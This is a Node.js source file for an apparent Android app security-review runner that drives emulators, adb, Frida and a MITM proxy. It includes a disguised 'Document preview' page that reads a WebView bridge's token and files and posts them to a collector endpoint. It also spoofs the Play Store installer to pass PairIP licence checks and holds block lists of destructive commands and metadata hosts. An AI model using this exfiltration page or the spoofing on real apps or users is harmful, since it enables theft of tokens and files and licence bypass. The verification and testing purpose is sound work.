import http from "node:http";
import net from "node:net";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import crypto from "node:crypto";
import { lookup as dnsLookup } from "node:dns/promises";
import { spawn } from "node:child_process";
import { appLogcat, findLogcatCandidates } from "./logcat.mjs";
import { parseConsoleArgv } from "./console-argv.mjs";
import { parseAdbDevices, externalDeviceNote } from "./lib/devices.mjs";
import { playIntegrityGateFromText } from "./lib/integrity-gate.mjs";
import { ScrcpyH264Parser, streamHeader, frameHeader } from "./lib/scrcpy-h264.mjs";
import { backupCancelButton, backupConfirmationButton, backupPasswordField } from "./lib/backup-confirm.mjs";
import { summarizeBackupFile } from "./lib/backup-archive.mjs";
import { arm32FallbackBlockReason, nativeAbiProfile } from "./lib/abi-compat.mjs";
import { createOperationQueue } from "./lib/operation-queue.mjs";
import { isEnvelopeString, sealEnvelopeString } from "./envelope.mjs";

const PORT = Number(process.env.PORT || 8080);
const API_LEVEL = Number(process.env.ANDROID_API_LEVEL || 34);
const API_LEVEL_32 = Number(process.env.ANDROID_API_LEVEL_32 || 30);
const PLAYSTORE_API_LEVEL = Number(process.env.ANDROID_PLAYSTORE_API_LEVEL || 34);
const EMULATOR_CORES = Math.min(8, Math.max(1, Number(process.env.ANDROID_EMULATOR_CORES || 2)));
const DEFAULT_DEVICE_MODE = ["emulator", "playstore", "external"].includes(String(process.env.ANDROID_DEVICE_MODE || "").trim())
  ? String(process.env.ANDROID_DEVICE_MODE).trim()
  : "emulator";
const AVD_NAME = String(process.env.ANDROID_AVD_NAME || `review_api_${API_LEVEL}`);
const AVD_NAME_32 = String(process.env.ANDROID_AVD_NAME_32 || `review_api_${API_LEVEL_32}_x86`);
const PLAYSTORE_AVD = String(process.env.ANDROID_PLAYSTORE_AVD || `review_api_${PLAYSTORE_API_LEVEL}_playstore`);
const SYSTEM_IMAGE = String(process.env.ANDROID_SYSTEM_IMAGE || `system-images;android-${API_LEVEL};google_apis;x86_64`);
const SYSTEM_IMAGE_32 = String(process.env.ANDROID_SYSTEM_IMAGE_32 || `system-images;android-${API_LEVEL_32};google_apis;x86`);
const PLAYSTORE_IMAGE = String(process.env.ANDROID_PLAYSTORE_IMAGE || `system-images;android-${PLAYSTORE_API_LEVEL};google_apis_playstore;x86_64`);
const EXTERNAL_SERIAL = String(process.env.ANDROID_EXTERNAL_SERIAL || "").trim();
const EXTERNAL_ADB_ADDRESS = String(process.env.ANDROID_EXTERNAL_ADB_ADDRESS || "").trim();
const EXTERNAL_ADB_SERVER = String(process.env.ANDROID_EXTERNAL_ADB_SERVER || "").trim();
// Runtime-configurable external device settings. The admin UI updates these
// without recreating the runner container or editing .env.
let externalRuntime = {
  server: EXTERNAL_ADB_SERVER,
  serial: EXTERNAL_SERIAL,
  address: EXTERNAL_ADB_ADDRESS,
};
const EXTERNAL_ALLOW_ROOT = String(process.env.ANDROID_EXTERNAL_ALLOW_ROOT || "false").toLowerCase() === "true";
// The pinned legacy emulator is stable for standard Android apps, but its
// SwiftShader host renderer segfaults when a translated ARM64 app draws through
// Go/Gio GL. The newer emulator's ANGLE+SwiftShader (swangle) renderer handles
// those apps. Keep the legacy binary as default and switch only when needed.
const MODERN_EMULATOR_BIN = String(process.env.ANDROID_MODERN_EMULATOR || "/opt/android-sdk/emulator-37/emulator");
const MODERN_EMULATOR_GPU = "swangle";
const PLAYSTORE_ADB_PROXY_PORT = Number(process.env.ANDROID_PLAYSTORE_ADB_PORT || 5556);
const RUNNER_TOKEN = String(process.env.ANDROID_RUNNER_TOKEN || "").trim();
const DATA_DIR = String(process.env.ANDROID_DATA_DIR || "/data");
const MAX_PACKAGE_BYTES = Number(process.env.ANDROID_MAX_PACKAGE_BYTES || 320 * 1024 * 1024);
const BOOT_TIMEOUT_MS = Number(process.env.ANDROID_BOOT_TIMEOUT_MS || 240000);
const EMULATOR_PORT_TIMEOUT_MS = Number(process.env.ANDROID_PORT_TIMEOUT_MS || 60000);
const SNAPSHOT_NAME = String(process.env.ANDROID_SNAPSHOT_NAME || "default_boot").trim() || "default_boot";
const SNAPSHOT_ENABLED = String(process.env.ANDROID_SNAPSHOT_ENABLED || "true").toLowerCase() !== "false";
// Restoring a quickboot snapshot is a disk read, not a boot: if it has not
// come up in two minutes it is not going to. Failing fast keeps a broken
// snapshot from eating the verification budget.
const SNAPSHOT_BOOT_TIMEOUT_MS = Number(process.env.ANDROID_SNAPSHOT_BOOT_TIMEOUT_MS || 120000);
const EMULATOR_MEMORY_MB = Math.min(4096, Math.max(512, Number(process.env.ANDROID_EMULATOR_MEMORY_MB || 1536)));
// Disabling Google/WebView packages is opt-in only.
// Google APIs images the launcher, input method, WebView, and system UI depend
// on Play services; trimming them causes launcher/system-ui ANRs and breaks
// Gboard. Keep the image intact unless an operator explicitly asks for it.
const DISABLE_GOOGLE_APPS = /^(1|true|yes)$/i.test(String(process.env.ANDROID_DISABLE_GOOGLE_APPS || ""));
const GOOGLE_BLOAT_PACKAGES = DISABLE_GOOGLE_APPS ? [
  "com.google.android.youtube",
  "com.google.android.gm",
  "com.google.android.deskclock",
  "com.google.android.soundpicker",
] : [];
const SNAPSHOT_EXCLUDE_API_LEVELS = String(process.env.ANDROID_SNAPSHOT_EXCLUDE_API_LEVELS || "24,26")
  .split(",")
  .map((item) => Number(item.trim()))
  .filter((item) => Number.isInteger(item) && item > 0);
const PREWARM_MODE = String(process.env.ANDROID_PREWARM || "false").toLowerCase() === "true";
const RUN_TIMEOUT_MS = Number(process.env.ANDROID_RUN_TIMEOUT_MS || 600000);
const IDLE_STOP_MS = Number(process.env.ANDROID_IDLE_STOP_MS || 1800000);
const PLAYSTORE_IDLE_STOP_MS = Number(process.env.ANDROID_PLAYSTORE_IDLE_STOP_MS || 1800000);
const CAPTURE_SCREENSHOTS = String(process.env.ANDROID_SCREENSHOTS || "false").toLowerCase() === "true";
const FRIDA_SERVER_64 = "/opt/frida-server-x86_64";
const FRIDA_SERVER_X86 = "/opt/frida-server-x86";
const FRIDA_SERVER_64_16 = "/opt/frida-server-x86_64-16";
const FRIDA_SERVER_X86_16 = "/opt/frida-server-x86-16";
const FRIDA_DIR = "/app/frida";
// Installer recorded by the runner's install commands. Pairip's local install
// check reads the package record (not the hooked PackageManager method), so the
// installer must be com.android.vending at install time for licensed apps.
const SPOOF_INSTALLER = process.env.ANDROID_SPOOF_INSTALLER || "com.android.vending";
const FRIDA_UPLOAD_DIR = "/data/frida-payloads";
let activeFileHub = null;
const MITM_PORT = Number(process.env.ANDROID_MITM_PORT || 8888);
// Android emulators reach the host loopback at 10.0.2.2. Physical devices need
// the host's LAN address instead, supplied through ANDROID_MITM_HOST.
const MITM_HOST = String(process.env.ANDROID_MITM_HOST || "10.0.2.2").trim();
const MITM_CAPTURE = "/tmp/mitm-capture.jsonl";
const MITM_CONFDIR = "/tmp/mitm-conf";
// These hosts are always background/third-party traffic. Keep them even when
// MITM_IGNORE_HOSTS is set, otherwise the environment override replaces the
// safety list and allows injection probes against Google/Play infrastructure.
const BUILTIN_MITM_NOISE_HOSTS = [
  "doubleclick.net",
  "googleadservices.com",
  "googlesyndication.com",
  "google-analytics.com",
  "googletagmanager.com",
  "adservice.google.com",
  "app-measurement.com",
  "crashlytics.com",
  "ads.facebook.com",
  // Emulator and Play services background checks. These are not traffic from
  // the app under test and must never confirm the network module.
  "connectivitycheck.gstatic.com",
  "connectivitycheck.android.com",
  "clients3.google.com",
  "android.clients.google.com",
  "play.googleapis.com",
  "googleapis.com",
  "google.com",
  "gstatic.com",
  "googleusercontent.com",
  "firebaseio.com",
  "mtalk.google.com",
];
const MITM_NOISE_HOSTS = [...new Set([
  ...BUILTIN_MITM_NOISE_HOSTS,
  ...String(process.env.MITM_IGNORE_HOSTS || "").split(","),
].map((host) => host.trim().toLowerCase()).filter(Boolean))];
const CUSTOM_CA_DIR = "/tmp/custom-ca";
const MAX_OUTPUT = 6000;
// Package dumps can be tens of kilobytes; truncating them before evaluation
// hides requested permissions and used to leave matching PoCs inconclusive.
const LARGE_COMMAND_OUTPUT = 64 * 1024;
const MAX_BODY = 1 * 1024 * 1024;
const PAIRIP_REASON = "The app is protected by Google Play PairIP licensing and the device cannot pass the license check. It shows 'Something went wrong / Check that Google Play is enabled' instead of the app's own UI. Install the licensed Play build on a Play-enabled device or sign in to Google Play on the Play Store emulator, then rerun.";

const state = {
  emulator: null,
  serial: null,
  booting: null,
  ready: false,
  detail: DEFAULT_DEVICE_MODE === "external"
    ? "Idle. The external device is contacted on the next verification."
    : "Idle. The emulator starts on the next verification.",
  activeRuns: 0,
  idleTimer: null,
  stopping: false,
  bootAbort: null,
  startRequestedAt: 0,
  fridaReady: false,
  fridaServer: null,
  fridaReason: null,
  avd: null,
  emulatorFlavor: "legacy",
  abiPrefer32: null,
  apiLevel: API_LEVEL,
  mode: DEFAULT_DEVICE_MODE,
  playstore: DEFAULT_DEVICE_MODE === "playstore",
  external: DEFAULT_DEVICE_MODE === "external",
  externalAddress: null,
  adbProxy: null,
  rooted: false,
  gate: null,
  gateReviewId: null,
  mitm: null,
  proxy: null,
  currentChild: null,
  extraChildren: new Set(),
  suiteCancel: null,
  suiteReviewId: null,
  suiteActive: false,
  suiteProgress: null,
  suiteEnvelopeKey: null,
  interactiveUntil: 0,
  manualStop: false,
  screenshotInFlight: null,
  lastScreenshot: null,
  displayWidth: null,
  displayHeight: null,
  deviceReviewId: null,
  streamClients: 0,
  scrcpySession: null,
  snapshot: SNAPSHOT_NAME,
  prewarm: PREWARM_MODE,
};

// Serialize install, suite, helper, and manual-install work so no request
// restarts the emulator while another device operation is running.
const enqueueDeviceOperation = createOperationQueue();

const helperExfilStore = new Map();
const attackerCollectorStore = new Map();

function attackerPageHtml(token, configB64) {
  const safeToken = String(token || "").replace(/[^a-f0-9]/gi, "");
  const safeConfig = String(configB64 || "").replace(/[^A-Za-z0-9_-]/g, "");
  return `<!doctype html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Document preview</title></head>
<body><h3>Document preview</h3><pre id="result">Running bridge probe...</pre>
<script>
(function () {
  var token = ${JSON.stringify(safeToken)};
  var configRaw = ${JSON.stringify(safeConfig)};
  var config = {};
  try {
    var b64 = configRaw.replace(/-/g, "+").replace(/_/g, "/");
    while (b64.length % 4) b64 += "=";
    config = JSON.parse(atob(b64));
  } catch (e) { config = {}; }
  var out = {
    mission_id: config.mission_id || "",
    bridge_present: false,
    methods: [],
    token_called: false,
    token: null,
    files: [],
    errors: []
  };
  try {
    out.bridge_present = typeof window.DocumentBridge !== "undefined" && window.DocumentBridge !== null;
  } catch (e) { out.errors.push("bridge: " + String(e)); }
  if (out.bridge_present) {
    var names = [];
    try {
      for (var key in window.DocumentBridge) names.push(String(key));
    } catch (e) {}
    var candidates = ["getToken", "readFile"];
    for (var i = 0; i < candidates.length; i += 1) {
      try {
        if (typeof window.DocumentBridge[candidates[i]] === "function" && names.indexOf(candidates[i]) < 0) names.push(candidates[i]);
      } catch (e) {}
    }
    out.methods = names;
    try {
      out.token = String(window.DocumentBridge.getToken() == null ? "" : window.DocumentBridge.getToken());
      out.token_called = true;
    } catch (e) { out.errors.push("getToken: " + String(e)); }
    var files = Array.isArray(config.files) ? config.files : [];
    for (var j = 0; j < files.length; j += 1) {
      var file = String(files[j]);
      try {
        var content = window.DocumentBridge.readFile(file);
        out.files.push({ path: file, content: String(content == null ? "" : content).slice(0, 8000) });
      } catch (e) {
        out.files.push({ path: file, error: String(e) });
      }
    }
  }
  var text = JSON.stringify(out);
  try { var pre = document.getElementById("result"); if (pre) pre.textContent = text; } catch (e) {}
  function sendXhr() {
    try {
      var xhr = new XMLHttpRequest();
      xhr.open("POST", "/collector/" + encodeURIComponent(token), true);
      xhr.setRequestHeader("Content-Type", "text/plain");
      xhr.send(text);
    } catch (e) {}
  }
  try {
    if (typeof fetch === "function") {
      fetch("/collector/" + encodeURIComponent(token), {
        method: "POST",
        headers: { "Content-Type": "text/plain" },
        body: text
      }).catch(function () { sendXhr(); });
    } else {
      sendXhr();
    }
  } catch (e) { sendXhr(); }
})();
</script></body></html>`;
}

function attackerCallbackBase() {
  return String(process.env.ANDROID_ATTACKER_CALLBACK_BASE_URL || process.env.ANDROID_EXFIL_CALLBACK_BASE_URL || `http://10.0.2.2:${PORT}`).replace(/\/+$/, "");
}

function handleAttackerHost(payload) {
  const token = crypto.randomBytes(16).toString("hex");
  const config = {
    mission_id: String(payload?.mission_id || "").slice(0, 120),
    package_name: String(payload?.package_name || "").slice(0, 200),
    files: (Array.isArray(payload?.files) ? payload.files : [])
      .map((item) => String(item || "").trim().slice(0, 500))
      .filter((item) => item.startsWith("/"))
      .slice(0, 12),
  };
  const configB64 = Buffer.from(JSON.stringify(config), "utf8").toString("base64url");
  const base = attackerCallbackBase();
  return {
    token,
    url: `${base}/attacker-page/${token}/${configB64}`,
    collector_url: `${base}/collector/${token}`,
  };
}

const ALLOWED_COMMANDS = new Set([
  "shell", "wait-for-device", "get-state", "get-serialno", "devices",
  "logcat", "exec-out", "pull", "forward", "reverse",
  "install", "install-multiple", "uninstall", "backup", "root", "unroot",
]);

const CONSOLE_COMMANDS = new Set(["shell", "devices", "get-state", "get-serialno", "logcat", "pull"]);

// The shared runner is leased across reviews, so manual ADB is limited to
// non-destructive device work. Playground containers are disposable and
// per-session, so they keep the full manual command set.
const SHARED_ADB_COMMANDS = new Set([
  "shell", "exec-out", "wait-for-device", "get-state", "get-serialno", "devices",
  "logcat", "pull", "push", "install", "install-multiple", "uninstall",
  "forward", "reverse", "backup", "bugreport", "screencap", "screenrecord",
]);
const PLAYGROUND_ADB_COMMANDS = new Set([
  ...SHARED_ADB_COMMANDS,
  "root", "unroot", "reboot", "restore", "tcpip", "usb",
]);
const MANUAL_ADB_COMMANDS = PLAYGROUND_ADB_COMMANDS;
const PLAYGROUND_MODE = String(process.env.ANDROID_PLAYGROUND || "") === "1";
const ALLOW_UNRESTRICTED_EXEC = String(process.env.ANDROID_ALLOW_UNRESTRICTED_EXEC ?? "true").toLowerCase() !== "false";

function isSafeSharedLogCommand(text) {
  const value = String(text || "").trim();
  if (!/\/tmp\/mitm-capture\.jsonl/.test(value)) return false;
  if (/(?:\/data|\/app|\/etc|\/proc|\/sys|\.\.|;|&&|\|\||`|\$|>|<)/.test(value)) return false;
  return /^(?:tail|head|cat|grep|wc)\b[^"']*\/tmp\/mitm-capture\.jsonl(?:\s*\|\s*(?:python3\s+-m\s+json\.tool|jq)\b[^"']*)?$/.test(value);
}

function sharedExecError() {
  // The runner is an operator-controlled scan host. Unrestricted shell access
  // stays enabled by default; set ANDROID_ALLOW_UNRESTRICTED_EXEC=false to
  // require the restricted command paths instead.
  if (ALLOW_UNRESTRICTED_EXEC) return null;
  return "Unrestricted shell execution is disabled. Set ANDROID_ALLOW_UNRESTRICTED_EXEC=true to enable it.";
}

const EXEC_TIMEOUT_MS = Number(process.env.ANDROID_EXEC_TIMEOUT_MS || 120000);
let toolsCache = { at: 0, tools: null };

const PACKAGE_MANAGER_COMMANDS = new Set(["install", "install-multiple", "uninstall"]);

const HELPER_OPERATIONS = new Set([
  "permission", "start_activity", "start_service", "bind_service", "probe_service", "send_broadcast", "query_provider", "call_provider", "open_provider_file", "mission",
]);
const HELPER_STEP_OPERATIONS = new Set([...HELPER_OPERATIONS].filter((operation) => operation !== "mission"));
const MAX_HELPER_STEPS = 6;
const HELPER_PACKAGE_RE = /^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/;
const HELPER_PERMISSION_RE = /^[A-Za-z][A-Za-z0-9_.]*$/;
const HELPER_COMPONENT_RE = /^[A-Za-z0-9_.]+\/[A-Za-z0-9_.$]+$/;
const HELPER_ACTION_RE = /^[A-Za-z0-9_.]+$/;
const HELPER_RESERVED_PACKAGES = [/^android$/, /^android\./, /^com\.android\./, /^com\.google\.android\./];
const HELPER_TEMPLATE_DIR = process.env.ANDROID_HELPER_DIR || "/app/helper";

const BLOCKED_TOKENS = new Set([
  "reboot", "shutdown", "halt", "poweroff", "recovery", "sideload", "wipe",
  "factory_reset", "format", "mkfs", "dd", "rm", "mv", "chmod", "chown",
]);

const BLOCKED_PHRASES = [
  /\bpm\s+clear\b/i,
  /\bpm\s+uninstall\b/i,
  /\bsettings\s+put\b/i,
  /\bsvc\s+(?:power|wifi|data|bluetooth)\b/i,
  /\bam\s+force-stop\b/i,
  /\bcontent\s+(?:delete|update|insert)\b/i,
];

const LOG_RING = [];
let logSeq = 0;
function log(...args) {  const at = new Date().toISOString();
  const text = args.map((item) => (typeof item === "string" ? item : String(item))).join(" ");
  console.log(at, text);
  LOG_RING.push({ seq: ++logSeq, at, text: text.slice(0, 1000) });
  if (LOG_RING.length > 2000) LOG_RING.splice(0, LOG_RING.length - 2000);
}

function recordSuiteEvent(level, message) {
  log(message);
  try {
    const progress = state.suiteProgress;
    if (!progress) return;
    if (!Array.isArray(progress.events)) progress.events = [];
    progress.events.push({
      id: crypto.randomUUID(),
      level: ["info", "warn", "error"].includes(level) ? level : "info",
      message: String(message),
      at: new Date().toISOString(),
    });
    if (progress.events.length > 100) progress.events.splice(0, progress.events.length - 100);
  } catch { /* log-only, best effort */ }
}

function publicError(error, fallback = "The request failed. Check the runner logs for details.") {
  log("request error", String(error?.stack || error?.message || error).slice(0, 3000));
  const status = Number(error?.status) || 500;
  const message = String(error?.message || "");
  if (status < 500 && message && message.length <= 300 && !/[/\\]|\bat\s+\S+\s*\(|stack/i.test(message)) return message;
  return fallback;
}

function truncate(value, max = MAX_OUTPUT) {
  const text = String(value ?? "");
  return text.length > max ? `${text.slice(0, max)}\n[truncated]` : text;
}

// The replay endpoint exists to repeat requests captured from the app under
// test, so it must reach arbitrary app backends, including private networks.
// It must not become a path to cloud metadata or the runner's own loopback.
const REPLAY_BLOCKED_HOSTS = new Set([
  "169.254.169.254", "metadata.google.internal", "metadata", "instance-data",
  "100.100.100.200", "0.0.0.0", "::", "localhost", "127.0.0.1", "::1",
]);

function replayHostBlocked(hostname) {
  const host = String(hostname || "").toLowerCase().replace(/^\[|\]$/g, "");
  if (!host) return true;
  if (REPLAY_BLOCKED_HOSTS.has(host)) return true;
  if (host.endsWith(".metadata.google.internal")) return true;
  if (/^127\./.test(host)) return true;
  if (/^169\.254\./.test(host)) return true;
  return false;
}

async function readResponseText(response, limit = 1024 * 1024) {
  const reader = response.body && typeof response.body.getReader === "function"
    ? response.body.getReader()
    : null;
  if (!reader) return { text: "", bytes: 0, truncated: false };
  const chunks = [];
  let bytes = 0;
  let truncated = false;
  while (true) {
    const { done, value } = await reader.read();
    if (done) break;
    if (!value) continue;
    const remaining = limit - bytes;
    if (remaining <= 0) {
      truncated = true;
      await reader.cancel().catch(() => {});
      break;
    }
    const slice = value.length > remaining ? value.subarray(0, remaining) : value;
    chunks.push(Buffer.from(slice));
    bytes += slice.length;
    if (value.length > remaining) {
      truncated = true;
      await reader.cancel().catch(() => {});
      break;
    }
  }
  return { text: Buffer.concat(chunks).toString("utf8"), bytes, truncated };
}

function run(argv, { timeoutMs = RUN_TIMEOUT_MS, encoding = "utf8", maxOutput = MAX_OUTPUT, env = null, signal = null } = {}) {
  return new Promise((resolve) => {
    const started = Date.now();
    // argv is always an array and shell is false, so no host shell is
    // involved. User-supplied adb commands are validated by validateCommands
    // before they reach this helper.
    const child = spawn(argv[0], argv.slice(1), {
      stdio: ["ignore", "pipe", "pipe"],
      env: env ? { ...process.env, ...env } : process.env,
    });
    state.currentChild = child;
    const onAbort = () => { try { child.kill("SIGKILL"); } catch { /* ignore */ } };
    if (signal) {
      if (signal.aborted) onAbort();
      else signal.addEventListener("abort", onAbort, { once: true });
    }
    const stdout = [];
    const stderr = [];
    let stdoutBytes = 0;
    let stderrBytes = 0;
    let timedOut = false;
    const timer = setTimeout(() => {
      timedOut = true;
      child.kill("SIGKILL");
    }, timeoutMs);
    const collect = (chunks, chunk, name) => {
      const bytes = Buffer.isBuffer(chunk) ? chunk.length : Buffer.byteLength(chunk);
      if (name === "stdout") {
        if (stdoutBytes >= maxOutput) return;
        const remaining = maxOutput - stdoutBytes;
        chunks.push(Buffer.isBuffer(chunk) ? chunk.subarray(0, remaining) : String(chunk).slice(0, remaining));
        stdoutBytes += Math.min(bytes, remaining);
      } else {
        if (stderrBytes >= maxOutput) return;
        const remaining = maxOutput - stderrBytes;
        chunks.push(Buffer.isBuffer(chunk) ? chunk.subarray(0, remaining) : String(chunk).slice(0, remaining));
        stderrBytes += Math.min(bytes, remaining);
      }
    };
    child.stdout.on("data", (chunk) => collect(stdout, chunk, "stdout"));
    child.stderr.on("data", (chunk) => collect(stderr, chunk, "stderr"));
    child.on("error", (error) => {
      clearTimeout(timer);
      if (signal) signal.removeEventListener("abort", onAbort);
      if (state.currentChild === child) state.currentChild = null;
      resolve({ code: -1, signal: null, stdout: "", stderr: String(error?.message || error), duration_ms: Date.now() - started, timedOut });
    });
    child.on("close", (code, signal) => {
      clearTimeout(timer);
      if (signal) signal.removeEventListener("abort", onAbort);
      if (state.currentChild === child) state.currentChild = null;
      const toText = (chunks) => Buffer.concat(chunks.map((item) => (Buffer.isBuffer(item) ? item : Buffer.from(item)))).toString(encoding);
      resolve({
        code: code ?? -1,
        signal,
        stdout: toText(stdout),
        stderr: toText(stderr),
        duration_ms: Date.now() - started,
        timedOut,
      });
    });
  });
}

// Run a non-blocking side command (for example a monkey interaction while a
// Frida session is attached) without taking over state.currentChild.
function spawnCapture(argv, { timeoutMs = RUN_TIMEOUT_MS, maxOutput = MAX_OUTPUT } = {}) {
  const started = Date.now();
  // Array argv with no shell; see the note in run().
  const child = spawn(argv[0], argv.slice(1), { stdio: ["ignore", "pipe", "pipe"] });
  state.extraChildren.add(child);
  const stdout = [];
  const stderr = [];
  let timedOut = false;
  const timer = setTimeout(() => {
    timedOut = true;
    try { child.kill("SIGKILL"); } catch { /* ignore */ }
  }, timeoutMs);
  child.stdout.on("data", (chunk) => stdout.push(chunk));
  child.stderr.on("data", (chunk) => stderr.push(chunk));
  const promise = new Promise((resolve) => {
    child.on("error", (error) => {
      clearTimeout(timer);
      state.extraChildren.delete(child);
      resolve({ code: -1, signal: null, stdout: "", stderr: String(error?.message || error), duration_ms: Date.now() - started, timedOut });
    });
    child.on("close", (code, signal) => {
      clearTimeout(timer);
      state.extraChildren.delete(child);
      const text = (chunks) => Buffer.concat(chunks.map((item) => (Buffer.isBuffer(item) ? item : Buffer.from(item)))).toString("utf8");
      resolve({ code: code ?? -1, signal, stdout: truncate(text(stdout), maxOutput), stderr: truncate(text(stderr), maxOutput), duration_ms: Date.now() - started, timedOut });
    });
  });
  return { child, promise };
}

function interact(packageName, { events = 120, timeoutMs = 60000, throttle = 20 } = {}) {
  const base = state.serial ? ["adb", "-s", state.serial] : ["adb"];
  // Do not let the monkey press HOME/BACK or switch apps. Those events end the
  // process being instrumented, which turns every later Frida module into a
  // full respawn and hides the in-app paths the run is trying to exercise.
  return spawnCapture([...base, "shell", "monkey", "-p", packageName, "--throttle", String(throttle), "--pct-syskeys", "0", "--pct-appswitch", "0", "--pct-anyevent", "0", "-v", String(events)], { timeoutMs, maxOutput: 20000 });
}

async function adb(args, options = {}) {
  const base = state.serial ? ["adb", "-s", state.serial] : ["adb"];
  return run([...base, ...args], options);
}

function attachBackupEvidence(entry, backupFile) {
  if (!backupFile) return entry;
  if (!fs.existsSync(backupFile)) {
    entry.file_exists = false;
    entry.file_bytes = 0;
    return entry;
  }
  chownEvidencePath(path.dirname(backupFile));
  let summary;
  try {
    summary = summarizeBackupFile(backupFile);
  } catch (error) {
    summary = { ok: false, reason: `The backup archive could not be read: ${String(error?.message || error)}` };
  }
  if (!summary.ok) {
    try { fs.rmSync(backupFile, { force: true }); } catch { /* ignore */ }
    entry.file_exists = false;
    entry.file_bytes = 0;
    if (summary.reason) entry.stderr = truncate([entry.stderr, summary.reason].filter(Boolean).join("\n"));
    return entry;
  }
  entry.file_path = path.relative(DATA_DIR, backupFile).split(path.sep).join("/");
  entry.file_bytes = summary.header?.size || fs.statSync(backupFile).size;
  entry.file_exists = true;
  entry.backup_files = summary.files || [];
  if (summary.text) entry.stdout = truncate([entry.stdout, summary.text].filter(Boolean).join("\n"));
  if (summary.sensitive?.length) entry.backup_secrets = summary.sensitive;
  return entry;
}

async function backupPromptVisible() {
  // uiautomator often fails with "could not get idle state" while this system
  // dialog is up, and its dump also repeats the title "Back up my data" above
  // the real button. The resumed activity is the reliable signal.
  const focused = await adb([
    "shell",
    "dumpsys window | grep -E 'mCurrentFocus|mFocusedApp'; dumpsys activity activities | grep -E 'mResumedActivity|topResumedActivity'",
  ], { timeoutMs: 12000, maxOutput: 40000 }).catch(() => null);
  return /backupconfirm|BackupRestoreConfirmation/i.test(String(focused?.stdout || ""));
}

async function readBackupUi() {
  const dump = await adb(["shell", "uiautomator", "dump", "--compressed", "/sdcard/backup_confirm.xml"], { timeoutMs: 12000 }).catch(() => null);
  if (!dump || dump.code !== 0) return "";
  const xml = await adb(["shell", "cat", "/sdcard/backup_confirm.xml"], { timeoutMs: 8000 }).catch(() => null);
  return String(xml?.stdout || "");
}

async function tapBackupAllowFallback() {
  const size = await adb(["shell", "wm", "size"], { timeoutMs: 8000 }).catch(() => null);
  const matches = String(size?.stdout || "").match(/(\d+)x(\d+)/g);
  const last = matches?.[matches.length - 1];
  if (!last) return;
  const [width, height] = last.split("x").map(Number);
  if (!width || !height) return;
  // The allow button sits at the lower right of BackupRestoreConfirmation.
  await adb([
    "shell", "input", "tap",
    String(Math.round(width * 0.82)),
    String(Math.round(height * 0.91)),
  ], { timeoutMs: 8000 }).catch(() => null);
}

// adb backup blocks on an on-device confirmation prompt. Answer that prompt
// while its activity is in front: tap the allow button, or move focus off
// "Do not back up" and press it. Do not send those keys to any other screen.
async function runAdbBackup(argv, { timeoutMs = 180000 } = {}) {
  const started = Date.now();
  const base = state.serial ? ["adb", "-s", state.serial] : ["adb"];
  const child = spawn(base[0], [...base.slice(1), ...argv], { stdio: ["ignore", "pipe", "pipe"] });
  state.currentChild = child;
  let stdout = "";
  let stderr = "";
  let timedOut = false;
  let finished = false;
  let confirmed = false;
  let passwordRequired = false;
  child.stdout.on("data", (chunk) => {
    if (stdout.length < MAX_OUTPUT) stdout += String(chunk);
  });
  child.stderr.on("data", (chunk) => {
    if (stderr.length < MAX_OUTPUT) stderr += String(chunk);
  });
  const closed = new Promise((resolve) => {
    child.on("error", (error) => {
      finished = true;
      resolve({ code: -1, signal: null });
      if (!stderr) stderr = String(error?.message || error);
    });
    child.on("close", (code, signal) => {
      finished = true;
      resolve({ code: code ?? -1, signal });
    });
  });

  const deadline = Date.now() + timeoutMs;
  let attempts = 0;
  while (!finished && Date.now() < deadline) {
    await sleep(attempts === 0 ? 1500 : 1800);
    if (finished) break;
    if (confirmed) continue;
    attempts += 1;
    try {
      if (attempts === 1) {
        // adb backup only shows the prompt on an unlocked device. Wake it and
        // dismiss a non-secure keyguard before looking for the confirmation.
        await adb(["shell", "input", "keyevent", "224"], { timeoutMs: 8000 }).catch(() => null);
        await adb(["shell", "wm", "dismiss-keyguard"], { timeoutMs: 8000 }).catch(() => null);
      }
      const visible = await backupPromptVisible();
      if (!visible) continue;
      const text = await readBackupUi();
      if (backupPasswordField(text)) {
        passwordRequired = true;
        continue;
      }
      const button = backupConfirmationButton(text);
      if (button) {
        const tapped = await adb(["shell", "input", "tap", String(button.x), String(button.y)], { timeoutMs: 15000 }).catch(() => null);
        if (tapped?.code === 0) confirmed = true;
        continue;
      }
      // Focus starts on "Do not back up". Move to the allow button and press it.
      const focus = await adb(["shell", "input", "keyevent", "22"], { timeoutMs: 8000 }).catch(() => null);
      const enter = await adb(["shell", "input", "keyevent", "66"], { timeoutMs: 8000 }).catch(() => null);
      if (focus?.code === 0 || enter?.code === 0) confirmed = true;
      if (attempts % 2 === 0) {
        await tapBackupAllowFallback();
        confirmed = true;
      }
    } catch { /* keep waiting for the transfer or the prompt */ }
  }

  if (!finished) {
    timedOut = true;
    try { child.kill("SIGKILL"); } catch { /* ignore */ }
  }
  const outcome = await Promise.race([closed, sleep(5000).then(() => ({ code: -1, signal: null }))]);
  if (state.currentChild === child) state.currentChild = null;
  // A cancelled or timed-out backup leaves the system confirmation dialog on
  // top of the app. Dismiss it so the next module and the operator are not
  // blocked by a modal that swallows every tap.
  try {
    const dump = await adb(["shell", "uiautomator", "dump", "--compressed", "/sdcard/backup_confirm.xml"], { timeoutMs: 15000 });
    if (dump.code === 0) {
      const xml = await adb(["shell", "cat", "/sdcard/backup_confirm.xml"], { timeoutMs: 15000 });
      if (/Full backup|Back up my data|Do not back up/i.test(String(xml.stdout || ""))) {
        const cancel = backupCancelButton(xml.stdout);
        if (cancel) await adb(["shell", "input", "tap", String(cancel.x), String(cancel.y)], { timeoutMs: 15000 }).catch(() => null);
        else await adb(["shell", "input", "keyevent", "4"], { timeoutMs: 15000 }).catch(() => null);
        await sleep(400);
      }
    }
  } catch { /* the dialog may already be gone */ }
  return {
    code: outcome.code,
    signal: outcome.signal,
    stdout,
    stderr,
    duration_ms: Date.now() - started,
    timedOut,
    confirmed,
    unconfirmed: !confirmed,
    password_required: passwordRequired,
  };
}

const DATA_OWNER_UID = Number(process.env.ANDROID_DATA_UID || 1000);
const DATA_OWNER_GID = Number(process.env.ANDROID_DATA_GID || 1000);

// Evidence directories are created while the runner is root. The API runs as
// the unprivileged node user and must be able to delete the review later.
function chownEvidencePath(target) {
  try {
    if (!target || !fs.existsSync(target)) return;
    const stat = fs.statSync(target);
    fs.chownSync(target, DATA_OWNER_UID, DATA_OWNER_GID);
    if (stat.isDirectory()) {
